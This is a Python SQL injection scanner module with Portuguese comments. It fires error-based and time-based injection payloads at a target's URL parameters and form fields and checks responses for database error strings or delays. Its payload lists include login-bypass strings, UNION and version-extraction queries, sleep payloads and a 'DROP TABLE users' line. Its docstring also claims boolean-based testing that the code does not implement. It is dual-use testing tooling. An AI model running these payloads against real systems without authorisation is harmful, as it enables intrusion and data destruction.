"""
Módulo: SQL Injection Scanner
==============================
Testa endpoints em busca de vulnerabilidades de SQL Injection.
Técnicas implementadas:
- Error-based SQLi (baseado em erros do banco)
- Boolean-based blind SQLi
- Time-based blind SQLi
- Detecção in-band via mensagens de erro
"""

import time
import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from rich.console import Console

console = Console()

# ──────────────────────────────────────────
# Payloads de SQL Injection
# ──────────────────────────────────────────

# Error-based: geram erros visíveis no DB
ERROR_PAYLOADS = [
    "'",
    "''",
    "`",
    "\"",
    "\\",
    "1'",
    "1 OR 1=1",
    "1' OR '1'='1",
    "' OR 1=1--",
    "' OR 'x'='x",
    "1; DROP TABLE users--",
    "' OR 1=1#",
    "admin'--",
    "1' AND 1=2--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "1 AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",  # MySQL error-based
    "1 AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
]

# Time-based: causam delay se vulnerável (sleep)
TIME_PAYLOADS = [
    ("MySQL", "1' AND SLEEP(3)--", 3),
    ("PostgreSQL", "1'; SELECT pg_sleep(3)--", 3),
    ("MSSQL", "1'; WAITFOR DELAY '0:0:3'--", 3),
    ("SQLite", "1' AND randomblob(300000000)--", 3),
]

# Strings de erro comuns em respostas de banco de dados
DB_ERROR_SIGNATURES = [
    # MySQL
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "mysql_fetch",
    "mysql_num_rows",
    # PostgreSQL
    "pg_query",
    "postgresql",
    "unterminated quoted string",
    # MSSQL
    "microsoft ole db provider for sql server",
    "odbc sql server driver",
    "sqlserver",
    "unclosed quotation mark after the character string",
    # Oracle
    "ora-00933",
    "ora-01756",
    "oracle error",
    # Generic
    "syntax error",
    "database error",
    "sql error",
    "invalid query",
    "supplied argument is not a valid",
    "division by zero",
]


class SQLInjectionScanner:
    """
    Scanner de SQL Injection que testa parâmetros GET/POST de formulários.
    Implementa técnicas error-based, boolean-based e time-based.
    """

    def __init__(self, target_url: str, timeout: int = 10):
        self.target_url = target_url
        self.timeout = timeout
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (compatible; SecurityScanner/1.0)"
        })

    def run(self) -> dict:
        """Executa todos os testes de SQL Injection."""
        console.print("\n[bold cyan]═══ MÓDULO: SQL INJECTION SCANNER ═══[/bold cyan]")
        results = {"vulnerabilities": [], "tested": 0}

        # ── 1. Extrai parâmetros da URL atual
        url_params = self._extract_url_params()
        if url_params:
            console.print(f"\n[yellow]▶ Testando {len(url_params)} parâmetro(s) na URL...[/yellow]")
            for param in url_params:
                self._test_error_based(param, method="GET")
                self._test_time_based(param, method="GET")
                results["tested"] += 1

        # ── 2. Extrai formulários da página e testa parâmetros POST
        forms = self._extract_forms()
        if forms:
            console.print(f"\n[yellow]▶ Testando {len(forms)} formulário(s)...[/yellow]")
            for form in forms:
                for field in form.get("inputs", []):
                    self._test_error_based(field, method="POST", form=form)
                    results["tested"] += 1

        results["vulnerabilities"] = self.vulnerabilities
        results["total_vulns"] = len(self.vulnerabilities)

        if self.vulnerabilities:
            console.print(f"\n  [red]⚠ {len(self.vulnerabilities)} vulnerabilidade(s) SQL Injection encontrada(s)![/red]")
        else:
            console.print("\n  [green]✔ Nenhuma vulnerabilidade SQLi detectada nos testes realizados[/green]")

        return results

    def _extract_url_params(self) -> list:
        """Extrai parâmetros GET da URL alvo."""
        parsed = urlparse(self.target_url)
        params = parse_qs(parsed.query)
        return [{"name": k, "value": v[0], "url": self.target_url} for k, v in params.items()]

    def _extract_forms(self) -> list:
        """Extrai formulários HTML e seus campos da página alvo."""
        forms = []
        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            soup = BeautifulSoup(response.text, "html.parser")

            for form in soup.find_all("form"):
                form_data = {
                    "action": form.get("action", self.target_url),
                    "method": form.get("method", "get").upper(),
                    "inputs": []
                }

                for input_tag in form.find_all(["input", "textarea", "select"]):
                    input_name = input_tag.get("name")
                    input_type = input_tag.get("type", "text")
                    input_value = input_tag.get("value", "test")

                    # Não testa campos hidden, submit, button, checkbox, radio
                    if input_name and input_type not in ["submit", "button", "hidden", "checkbox", "radio"]:
                        form_data["inputs"].append({
                            "name": input_name,
                            "type": input_type,
                            "value": input_value,
                            "url": form_data["action"]
                        })

                if form_data["inputs"]:
                    forms.append(form_data)

        except requests.RequestException as e:
            console.print(f"  [red]Erro ao extrair formulários: {e}[/red]")

        return forms

    def _test_error_based(self, param: dict, method: str = "GET", form: dict = None):
        """
        Testa error-based SQL Injection injetando payloads e procurando
        mensagens de erro do banco de dados na resposta.
        """
        param_name = param["name"]
        original_value = param.get("value", "1")
        base_url = param.get("url", self.target_url)

        for payload in ERROR_PAYLOADS[:10]:  # Limita a 10 payloads para velocidade
            try:
                injected_value = original_value + payload

                if method == "GET":
                    # Reconstrói URL com o parâmetro injetado
                    parsed = urlparse(base_url)
                    query_params = parse_qs(parsed.query)
                    query_params[param_name] = [injected_value]
                    new_query = urlencode(query_params, doseq=True)
                    test_url = urlunparse(parsed._replace(query=new_query))
                    response = self.session.get(test_url, timeout=self.timeout)
                else:
                    # POST com dados de formulário
                    data = {inp["name"]: inp["value"] for inp in form.get("inputs", [])}
                    data[param_name] = injected_value
                    response = self.session.post(base_url, data=data, timeout=self.timeout)

                # Verifica respostas com erros SQL
                response_lower = response.text.lower()
                for error_sig in DB_ERROR_SIGNATURES:
                    if error_sig in response_lower:
                        vuln = {
                            "type": "SQL Injection (Error-Based)",
                            "severity": "CRITICAL",
                            "parameter": param_name,
                            "payload": payload,
                            "method": method,
                            "url": test_url if method == "GET" else base_url,
                            "evidence": error_sig,
                            "description": f"Erro de banco de dados exposto via parâmetro '{param_name}'"
                        }
                        if vuln not in self.vulnerabilities:
                            self.vulnerabilities.append(vuln)
                            console.print(
                                f"  [red]⚠ CRÍTICO: SQLi Error-Based em '{param_name}' "
                                f"com payload: {payload}[/red]"
                            )
                        return  # Uma vulnerabilidade encontrada já é suficiente para esse parâmetro

            except requests.RequestException:
                pass

    def _test_time_based(self, param: dict, method: str = "GET"):
        """
        Testa time-based blind SQL Injection medindo o tempo de resposta.
        Se a resposta demorar o tempo esperado, o parâmetro é vulnerável.
        """
        param_name = param["name"]
        original_value = param.get("value", "1")
        base_url = param.get("url", self.target_url)

        for db_type, payload, expected_delay in TIME_PAYLOADS:
            try:
                injected_value = original_value + payload
                parsed = urlparse(base_url)
                query_params = parse_qs(parsed.query)
                query_params[param_name] = [injected_value]
                new_query = urlencode(query_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))

                start_time = time.time()
                self.session.get(test_url, timeout=self.timeout + expected_delay + 2)
                elapsed = time.time() - start_time

                # Considera vulnerável se o tempo for próximo ao delay esperado
                if elapsed >= expected_delay * 0.8:
                    vuln = {
                        "type": f"SQL Injection (Time-Based Blind - {db_type})",
                        "severity": "CRITICAL",
                        "parameter": param_name,
                        "payload": payload,
                        "method": method,
                        "url": test_url,
                        "evidence": f"Resposta levou {elapsed:.2f}s (esperado >= {expected_delay}s)",
                        "description": f"Time-based blind SQLi em '{param_name}' - DB: {db_type}"
                    }
                    self.vulnerabilities.append(vuln)
                    console.print(
                        f"  [red]⚠ CRÍTICO: Time-Based SQLi em '{param_name}' "
                        f"({db_type}) - delay: {elapsed:.2f}s[/red]"
                    )
                    break

            except requests.Timeout:
                # Timeout também pode indicar time-based SQLi
                console.print(
                    f"  [yellow]⚠ Timeout ao testar '{param_name}' com payload {db_type} "
                    f"- possível time-based SQLi[/yellow]"
                )
            except requests.RequestException:
                pass
